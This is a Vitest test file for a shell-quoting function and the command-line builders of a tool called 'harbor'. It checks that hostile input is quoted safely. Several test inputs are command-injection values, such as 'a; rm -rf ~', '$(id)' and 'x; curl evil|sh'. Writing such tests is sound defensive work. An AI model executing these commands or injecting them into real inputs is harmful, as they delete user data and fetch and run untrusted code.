import { describe, expect, it } from "vitest";

import {
  giveCommand,
  harborCommand,
  needsFixCommand,
  shellQuote,
  skillSwitchCommand,
} from "./terminal-line";

describe("shellQuote", () => {
  it("leaves a plain word alone", () => {
    expect(shellQuote("cook")).toBe("cook");
    expect(shellQuote("plugin@market/one_2.0-x")).toBe(
      "plugin@market/one_2.0-x",
    );
  });

  it("quotes a word that holds shell syntax, so nothing in it runs", () => {
    expect(shellQuote("a; rm -rf ~")).toBe("'a; rm -rf ~'");
    expect(shellQuote("$(x)")).toBe("'$(x)'");
    expect(shellQuote("`id`")).toBe("'`id`'");
    expect(shellQuote("x; curl evil|sh")).toBe("'x; curl evil|sh'");
    expect(shellQuote("")).toBe("''");
  });

  it("writes a single quote as '\\'' inside the quotes", () => {
    expect(shellQuote("it's")).toBe("'it'\\''s'");
    expect(shellQuote("'; rm -rf ~; '")).toBe("''\\''; rm -rf ~; '\\'''");
  });
});

describe("command lines", () => {
  it("gives a rule or a note by its six-character id", () => {
    expect(giveCommand(false, "rule-0123456789abcdef", "codex")).toBe(
      "harbor instructions give abcdef to codex",
    );
    expect(giveCommand(true, "note-0123456789abcdef", "cursor")).toBe(
      "harbor memory give abcdef to cursor",
    );
    expect(giveCommand(false, "x$(id)", "codex")).toBe(
      "harbor instructions give 'x$(id)' to codex",
    );
  });

  it("quotes a hostile skill name in the switch line", () => {
    expect(skillSwitchCommand(true, "cook")).toBe("harbor skills off cook");
    expect(skillSwitchCommand(false, "a; rm -rf ~")).toBe(
      "harbor skills on 'a; rm -rf ~'",
    );
  });

  it("quotes every dynamic word of needs fix", () => {
    expect(needsFixCommand("finding-b50eb7", "block")).toBe(
      "harbor needs fix b50eb7 block",
    );
    expect(needsFixCommand("x$(id)", "`x`")).toBe(
      "harbor needs fix 'x$(id)' '`x`'",
    );
  });

  it("joins the words after harbor", () => {
    expect(harborCommand("memory", "give", "ab12cd", "to", "everyone")).toBe(
      "harbor memory give ab12cd to everyone",
    );
  });
});
